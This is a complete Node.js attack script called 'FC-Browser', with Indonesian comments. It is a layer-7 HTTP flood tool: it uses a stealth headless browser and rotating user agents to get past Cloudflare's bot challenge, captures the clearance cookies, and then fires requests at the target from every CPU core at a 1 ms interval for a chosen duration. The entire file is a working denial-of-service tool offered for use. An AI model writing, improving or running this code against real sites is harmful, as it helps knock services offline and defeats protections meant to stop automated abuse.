const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
const fs = require('fs');
const os = require('os');
const { request } = require('undici');
const args = process.argv.slice(2);

if (args.length < 2) {
  return console.log(`FC-Browser V1.0.0 (Bypass Cloudflare Captcha / UAM)
  
Usage: node FC-Browser.js [url] [time]
--proxy proxy.txt if you using proxy file to start FC-Browser`);
}

const target = args[0];
const time = parseInt(args[1], 10);

// Menambahkan plugin stealth
puppeteer.use(StealthPlugin());

// Fungsi untuk mengambil user-agent dari file ua.txt
function getUserAgents() {
  const uaFilePath = './ua.txt'; // Tentukan path file ua.txt
  if (!fs.existsSync(uaFilePath)) {
    throw new Error('User agent file ua.txt not found!');
  }

  const userAgents = fs.readFileSync(uaFilePath, 'utf-8').split('\n').map(ua => ua.trim());
  return userAgents;
}

// Fungsi untuk menangani CAPTCHA secara manual
async function solveCaptchaManually(page) {
  console.log('[!] CAPTCHA detected. Attempting to solve manually by simulating clicks.');

  // Tentukan koordinat klik CAPTCHA (Anda bisa mengubahnya sesuai dengan posisi yang sesuai di halaman)
  const clickX = 219;
  const clickY = 279;

  await page.mouse.click(clickX, clickY);  // Klik pada area yang diinginkan untuk memulai CAPTCHA
  console.log('[+] CAPTCHA solved by clicking.');
}

async function visitPage(originalUrl) {
  const browser = await puppeteer.launch({
    headless: true,
    args: [
      '--no-sandbox',
      '--disable-setuid-sandbox',
      '--start-maximized',
      '--disable-infobars',
      '--disable-web-security',
      '--disable-blink-features=AutomationControlled',
    ],
  });

  const page = await browser.newPage();

  // Ambil user-agent secara acak dari file ua.txt
  const userAgents = getUserAgents();
  const userAgent = userAgents[Math.floor(Math.random() * userAgents.length)];

  await page.setUserAgent(userAgent);
  await page.setViewport({ width: 1280, height: 800 });

  console.log(`[!] Navigating to URL: ${originalUrl}`);

  // Set timer untuk menghentikan proses setelah waktu selesai
  const timeout = setTimeout(async () => {
    console.log(`[+] Time is up! Stopping browser and flood process.`);
    await browser.close();
    process.exit(0); // Menghentikan script
  }, time * 1000);

  try {
    await page.goto(originalUrl, { waitUntil: 'networkidle2', timeout: 60000 });  // Timeout untuk pemuatan lebih cepat

    const isCFProtect = await page.evaluate(() => {
      const titleText = document.title.toLowerCase();
      return titleText.includes('just a moment');
    });

    if (isCFProtect) {
      console.log('[-] Detected CF Protection - Initiating bypass');

      // Coba untuk mengatasi CAPTCHA secara manual
      await solveCaptchaManually(page);

      // Tunggu agar Cloudflare selesai memproses dan cookie diatur
      await page.waitForNavigation({ waitUntil: 'domcontentloaded', timeout: 30000 });

      // Ambil cookies setelah berhasil melewati proteksi Cloudflare
      const cookies = await page.cookies();
      const cookieHeader = cookies
        .map((cookie) => `${cookie.name}=${cookie.value}`)
        .join('; ');

      // Simpan cookie ke file untuk digunakan selanjutnya
      fs.writeFileSync('cookies.txt', cookieHeader);
      console.log(`[+] Cookies saved: ${cookieHeader}`);

      console.log(
        `[+] Starting Flooding To ${target} For ${time} Seconds`
      );
      flood(target, userAgent, cookieHeader, time);
    } else {
      console.log('[+] No CF Protection detected - Proceeding normally');
      console.log(`[+] Starting Flooding To ${target} For ${time} Seconds`);
      flood(target, userAgent, '', time);
    }
  } catch (error) {
    console.error('An error occurred:', error);
  }
}

async function flood(url, userAgent, cookieHeader, time) {
  const endTime = Date.now() + time * 1000;
  const cpuCount = os.cpus().length; // Number of CPU cores

  async function sendRequest() {
    try {
      await request(url, {
        headers: {
          'User-Agent': userAgent,
          Cookie: cookieHeader,
        },
      });
      //console.log(`Response Status Code: ${response.status}`);
    } catch (error) {
      //console.error(`Request failed with error: ${error.message}`);
    }
  }

  // Create a flood process for each CPU core
  for (let i = 0; i < cpuCount; i++) {
    const intervalId = setInterval(() => {
      if (Date.now() >= endTime) {
        clearInterval(intervalId);
        console.log(`[+] Flood completed for core ${i + 1}`);
      } else {
        sendRequest();
      }
    }, 1); // 1 ms interval per core
  }

  console.log(`[+] Flood started on ${cpuCount} cores for ${time} seconds`);
}

// Ganti dengan URL yang ingin Anda kunjungi
visitPage(target);